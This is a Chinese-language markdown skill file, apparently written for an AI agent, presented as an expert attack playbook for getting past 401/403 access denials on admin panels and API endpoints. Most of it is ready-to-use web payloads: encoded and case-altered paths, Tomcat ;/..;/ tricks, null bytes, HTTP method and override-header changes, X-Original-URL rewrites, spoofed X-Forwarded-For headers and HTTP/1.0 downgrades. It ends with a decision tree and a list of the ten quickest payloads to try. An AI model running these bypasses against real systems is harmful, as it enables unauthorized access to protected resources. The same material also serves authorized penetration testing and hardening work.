---
name: 401-403-bypass-techniques
description: >-
  401/403 绕过——管理面板、API 端点、受限路径出现拒绝访问时用。
category: web
layer: technique
tags: [technique, web, 401, 403]
---

# 技能：401/403 绕过技术 —— 专家攻击剧本

> **加载判据**：全面的 401/403 禁止访问绕过技术。

## 1. 路径操纵绕过

核心思路：反向代理/WAF 检查一种路径格式，而后端按不同方式规范化。

### 1.1 末尾斜杠 / 缺少斜杠

```
/admin      → 403
/admin/     → 200  ✓（末尾斜杠）
/admin/.    → 200  ✓（末尾点）
```

### 1.2 大小写敏感性

```
/admin      → 403
/Admin      → 200  ✓
/ADMIN      → 200  ✓
/aDmIn      → 200  ✓
```

适用情况：代理规则区分大小写，但后端不区分（常见于 Windows/IIS）。

### 1.3 URL 编码

```
/admin          → 403
/%61dmin        → 200  ✓（编码 'a'）
/admi%6e        → 200  ✓（编码 'n'）
/%61%64%6d%69%6e → 200  ✓（完全编码）
```

### 1.4 双重 URL 编码

```
/admin              → 403
/%2561dmin          → 200  ✓（%25 = %，解码两次：%61 → a）
/admin%252f         → 200  ✓
/admin..%252f       → 200  ✓
```

### 1.5 Unicode / UTF-8 编码

```
/admin          → 403
/admi%C0%AE     → 200  ✓（'.' 的超长 UTF-8 编码）
/admi%C0%6E     → 200  ✓（超长编码）
/%C0%AFadmin    → 200  ✓（'/' 的超长编码）
```

### 1.6 点段 / 路径遍历

```
/admin          → 403
/./admin        → 200  ✓
//admin         → 200  ✓
/admin/./       → 200  ✓
/.//admin       → 200  ✓
/admin..;/      → 200  ✓（Tomcat 路径参数）
```

### 1.7 空字节

```
/admin          → 403
/admin%00       → 200  ✓
/admin%00.json  → 200  ✓
/%00/admin      → 200  ✓
```

### 1.8 路径参数注入

```
/admin          → 403
/admin;foo=bar  → 200  ✓（Tomcat/Java 将 ; 视为路径参数）
/admin;         → 200  ✓
/admin;x        → 200  ✓
```

### 1.9 末尾特殊字符

```
/admin%20（空格）  /admin%09（制表符）   /admin?（空查询）
/admin.json        /admin.html       /admin/~
```

### 1.10 反斜杠（Windows/IIS）

```
/admin\    /admin\..\/    \..\admin
```

### 1.11 组合路径技巧

```
///admin///    /./admin/./    /admin/..;/admin（Tomcat）    /%2e/admin
```## 2. HTTP 方法绕过

### 2.1 直接更换方法

```
GET  /admin → 403
POST /admin → 200  ✓
PUT  /admin → 200  ✓
PATCH /admin → 200  ✓
DELETE /admin → 200  ✓
OPTIONS /admin → 200  ✓（可能泄露允许的方法）
TRACE /admin → 200  ✓（可能回显请求头 —— XST）
HEAD /admin → 200  ✓（与 GET 相同但无响应体 —— 确认访问权限）
```

### 2.2 方法覆盖头

当代理按方法拦截，但后端读取覆盖头时：

```http
GET /admin HTTP/1.1
X-HTTP-Method-Override: PUT

GET /admin HTTP/1.1
X-Method-Override: POST

GET /admin HTTP/1.1
X-HTTP-Method: DELETE

POST /admin HTTP/1.1
X-HTTP-Method-Override: PATCH
_method=PUT  （在 POST 体中 —— Rails、Laravel）
```

### 2.3 自定义 / 无效方法

```
FOOBAR /admin HTTP/1.1     → 某些 ACL 只检查 GET/POST
GETS /admin HTTP/1.1       → 类似拼写错误的方法可能绕过
CONNECT /admin HTTP/1.1    → 代理可能建立隧道
PROPFIND /admin HTTP/1.1   → WebDAV 方法
MOVE /admin HTTP/1.1       → WebDAV 方法
```## 3. 基于请求头的绕过

### 3.1 URL 重写头（Nginx/IIS）

这些头告诉后端"真实" URL，从而绕过代理层的路径检查：

```http
GET / HTTP/1.1
X-Original-URL: /admin

GET / HTTP/1.1
X-Rewrite-URL: /admin
```

代理看到的是 `GET /`（允许），但后端路由到 `/admin`。

### 3.2 IP 欺骗头（绕过白名单）

可尝试的头（取值均为 `127.0.0.1`、`10.0.0.1`、`0.0.0.0`、`::1`）：

```http
X-Forwarded-For | X-Real-IP | X-Originating-IP | X-Remote-IP
X-Remote-Addr | X-Client-IP | True-Client-IP | Cluster-Client-IP
X-ProxyUser-IP | X-Custom-IP-Authorization | Forwarded: for=127.0.0.1
```

IP 编码变体：`0177.0.0.1`（八进制）、`2130706433`（十进制）、`0x7f000001`（十六进制）、`localhost`

### 3.3 其他头技巧

```http
Referer: https://target.com/admin     # 绕过 Referer 检查
Origin: https://target.com             # 绕过 Origin 检查
Host: localhost                         # Host 头操纵
X-Forwarded-Host: localhost            # 转发的 host
Content-Type: application/json         # 切换 Content-Type
X-Requested-With: XMLHttpRequest       # AJAX 标志
```## 4. 协议版本绕过

```http
# HTTP/1.0（某些 ACL 仅适用于 HTTP/1.1）
GET /admin HTTP/1.0

# HTTP/0.9（极其老旧 —— 无请求头）
GET /admin

# HTTP/2 伪头技巧
:method: GET
:path: /admin
:authority: target.com
# 针对 H2 的绕过参见 ../http2-specific-attacks/SKILL.md
```## 5. 动词篡改 + 路径组合

组合多种技术以提高成功率：

```http
POST / HTTP/1.1                          # 方法覆盖 + URL 重写
X-Original-URL: /admin
X-HTTP-Method-Override: GET

GET /%61dmin HTTP/1.1                    # IP 欺骗 + 路径编码
X-Forwarded-For: 127.0.0.1

GET /Admin HTTP/1.0                      # 协议 + 大小写 + IP 欺骗
X-Forwarded-For: 127.0.0.1
```## 6. 特定技术栈的绕过

| 服务器 | 关键技巧 |
|---|---|
| **Apache** | `/admin/`（末尾斜杠）、`/.admin`（点前缀）、`/admin%0d`（CR） |
| **Nginx** | `/Admin`（大小写）、`/admin../`（规范化）、`X-Original-URL: /admin` |
| **IIS/ASP.NET** | `/admin;.css`（路径参数+扩展名）、`/admin\`（反斜杠）、`/admin::$DATA`（ADS）、`/admin%20` |
| **Tomcat/Java** | `/admin;foo`（路径参数）、`/admin..;/`（遍历）、`/;/admin`（空参数） |
| **Spring** | `/admin.anything`（后缀匹配，旧版）、`/admin/`（末尾斜杠） |
## 7. 自动化工具

| 工具 | 用途 | URL |
|---|---|---|
| **byp4xx** | 全面的 403 绕过扫描器 | github.com/lobuhi/byp4xx |
| **403bypasser** | 自动化头/路径/方法绕过 | github.com/sting8k/403bypasser |
| **dirsearch** | 带编码变体的目录爆破 | github.com/maurosoria/dirsearch |
| **feroxbuster** | 递归内容发现 | github.com/epi052/feroxbuster |
| **Burp Intruder** | 用于手动测试的自定义 payload 列表 | portswigger.net |

### byp4xx 用法

```bash
# 基本用法
./byp4xx.sh https://target.com/admin

# 输出显示所有尝试过的绕过及其响应码
# 200/301/302 响应 = 可能找到了绕过
```## 8. 决策树

```
在某个路径上遇到 401 或 403？
│
├── 首先尝试路径操纵（成功率最高）
│   ├── /path/      （末尾斜杠）
│   ├── /PATH       （大小写变更）
│   ├── /path%20    （末尾空格）
│   ├── /./path     （点段）
│   ├── //path      （双斜杠）
│   ├── /path;x     （路径参数 —— Java/Tomcat）
│   ├── /path..;/   （Tomcat 专用）
│   ├── /%2e/path   （编码的点）
│   ├── /path%00    （空字节）
│   ├── /path%23    （编码的 #）
│   └── 结果？→ 200 = 找到绕过
│
├── 路径技巧失败 → 尝试方法绕过
│   ├── POST/PUT/PATCH/DELETE/OPTIONS
│   ├── HEAD（与 GET 相同但无响应体）
│   ├── X-HTTP-Method-Override: PUT
│   └── TRACE（可能回显认证头 —— XST）
│
├── 方法技巧失败 → 尝试请求头绕过
│   ├── X-Original-URL: /path      （Nginx/IIS 重写）
│   ├── X-Rewrite-URL: /path       （同样原理）
│   ├── X-Forwarded-For: 127.0.0.1（IP 白名单）
│   ├── X-Real-IP: 127.0.0.1
│   ├── True-Client-IP: 127.0.0.1
│   └── Referer: https://target.com/path
│
├── 请求头技巧失败 → 尝试协议绕过
│   ├── 用 HTTP/1.0 代替 1.1
│   ├── HTTP/2 h2c 走私（../http2-specific-attacks/）
│   └── WebSocket 升级
│
├── 单一技术失败 → 尝试组合
│   ├── 方法 + 路径：POST /PATH/
│   ├── 请求头 + 路径：X-Forwarded-For + /path%20
│   ├── 三者全部：POST + X-Original-URL + IP 头
│   └── 协议 + 路径：HTTP/1.0 + 编码路径
│
├── 所有绕过都失败 → 考虑替代方案
│   ├── 请求走私（../request-smuggling/）→ 绕过 ACL
│   ├── SSRF（../ssrf-server-side-request-forgery/）→ 从服务端访问
│   ├── IDOR（../idor-broken-object-authorization/）→ 直接访问数据
│   └── 认证缺陷（../authbypass-authentication-flaws/）→ 登录绕过
│
└── 用 byp4xx / 403bypasser 自动扫描以确保完整覆盖
```## 9. 快速参考 —— 关键 payload

```http
# 十大快速收获（优先尝试这些）
GET /admin/     HTTP/1.1        # 末尾斜杠
GET /Admin      HTTP/1.1        # 大小写变更
GET /admin%20   HTTP/1.1        # 末尾空格
GET /./admin    HTTP/1.1        # 点段
GET //admin     HTTP/1.1        # 双斜杠
POST /admin     HTTP/1.1        # 方法变更
GET / HTTP/1.1                  # X-Original-URL 绕过
X-Original-URL: /admin
GET /admin HTTP/1.1             # IP 白名单绕过
X-Forwarded-For: 127.0.0.1
GET /admin;.css HTTP/1.1        # IIS 路径参数
GET /admin..;/ HTTP/1.1         # Tomcat 绕过
```
